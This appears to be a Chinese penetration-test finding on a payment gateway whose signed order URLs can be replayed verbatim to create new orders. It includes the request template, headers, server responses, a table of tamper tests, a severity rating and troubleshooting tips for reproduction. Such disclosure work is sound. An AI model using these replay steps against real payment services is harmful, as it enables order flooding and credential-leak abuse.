# /pay/paysubmit/<siteCode> 签名 URL 可重放（nonce 未消费，时效窗 ≥781 秒）

> 原始 vuln_class：signature-replay。归到 auth-bypass 因为本质是签名校验控制（nonce/时效）缺失。

## 一、前置条件
- 一个**真实会员账号**的 token（本例自有合成账号 292611903）。
- **一份已签名的 paysubmit URL**：来源只需浏览器历史 / Referer / 访问日志 / 客服截图——
  `token` 与 `signKey` 都以明文放在 query 中，签名串本身不需要任何爆破或逆向。
- 固定头族：`siteCode` / `currency: CNY` / `language: zh` / `platformType: 5` / `domain: <主站域名>` /
  `x-data-mode: plain` / `token: <token>` / `UserId: <uid>` / `Sign-key: <signKey>`。

## 二、真实入口的形态（重要：不要再只打 /top/v2/submit/pback）

当前版本前端**真实走** `GET /pay/paysubmit/<siteCode>`（浏览器全程不发 pback）。
把 pback 当成唯一建单入口会得出"通道不可构造"的错误结论。

```
GET /pay/paysubmit/526?siteCode=526&token=<token>&currency=CNY&language=zh&platformType=5
    &amount=10&username=<uid>&time=<unix 秒>&currencyCode=CNY&source=web&version=5&pnt=NORMAL&mr=0
    &tk=<token>&fp=<指纹>&xDevice=0-1&ld=<uuid>&actRds=<urlencoded>
    &rn=<8位 nonce>&payEntryId=103003000&cut=1&payplatformid=<id>&merchCode=walletpay
    &sign=<32 位 hex>&webUrl=<主站域名>&signKey=<4 位>&webVersion=<ms>&channelType=
```

## 三、命中：原样重放仍建单

把浏览器抓到的 URL **逐字**重放（不改 `time`/`rn`/`sign` 任一参数）：

```http
GET /pay/paysubmit/526?<原样 query>
Host: <paycenter 域名>
siteCode: 526
currency: CNY
language: zh
platformType: 5
domain: <主站域名>
x-data-mode: plain
token: <token>
UserId: <uid>
Sign-key: <signKey>
```
→ `HTTP/2 200 / 585B`

```json
{"code":0,"msg":"success","data":{"code":"0","msg":"成功","success":true,"type":"URL",
 "data":"https://<支付页>/scanPay?params=...&lang=zh_CN",
 "orderNo":"210052625040174528233",
 "outTradeNo":"CZ2611092336037718",
 "createTime":1794238563,"version":5}}
```
响应头 `x-env-paycenter-payment:0` / `x-env-paycenter-main:0` / `x-env-backcenter-biz-finance:0` ⇒ 真进 paycenter。

**关键数**：URL 内 `time=1794235782`，响应 `createTime=1794238563`，相差 **781 秒**；同一 `rn`/`sign` 未被拒绝、也未被消费。
⇒ nonce 未落去重存储，签名时效窗口 ≥781 秒。

## 四、边界：签名字段真实覆盖 amount（本缺陷不是金额篡改）

| 变体 | 结果 |
|---|---|
| 原样重放 | `200`，`code:0`，新建订单 |
| 仅把 `amount=10` 改 `100000`，`sign` 等其余逐字不动 | `200 / 529B`，`data.code=314014`「参数签名校验失败」，`outTradeNo` 为空 |
| `sign` 全置 `0` | `314014` |
| 删 `sign`+`signKey` | `312032`「支付关键数据为空」 |

⇒ 签名覆盖 `amount`，**不能改金额**；本条只是「已签名建单请求可重放 / 可外泄面」。
重复重放仅产生未支付订单，**不产生入账或上分**，未推进任何支付/回调。

## 五、影响（定 low）
1. 同一签名 URL 在 13 分钟后仍可无限次建单（nonce 未消费 + 时效窗过宽），可被用来批量制造未支付订单、污染订单表/风控计数。
2. `token` 与 `signKey` 明文在 query → 经日志、Referer、浏览器历史、客服截图即可外泄完整的"可复现建单凭据"。
3. 未取得资金动作，未篡改金额，未触发回调 ⇒ low。

## 六、证伪条件
1. 原样重放返回签名错误（`314014`）或 `rn` 已用错误 → 重放结论失效。
2. 只改 `amount` 也返回 `code:0` → 则升级为金额篡改，本条的 low 定级作废。
3. 重放后 `createTime` 与 URL `time` 之差为 0 且服务端强制刷新时间戳 → 需重新判定是否是同一签名被接受。

## 七、失败时的常见原因
1. **头族不全**（缺 `signKey`/`UserId`/`token`）→ 落 312032 或参数错误。
2. **URL 被手工改写**（URL 编码、参数顺序、空白）→ `sign` 失配，回 314014。
3. **打错域名**：必须打 paycenter 的 `/pay/paysubmit/*`，不是主站前端，也不是 `/top/v2/submit/pback`。
4. **token 已失效** → 先重新登录取新 token，再重新抓一份新的签名 URL。
5. 把 `x-env-*` 响应头当作"已入账"证据 → 那只是服务归属标记，入账要看回调与账变。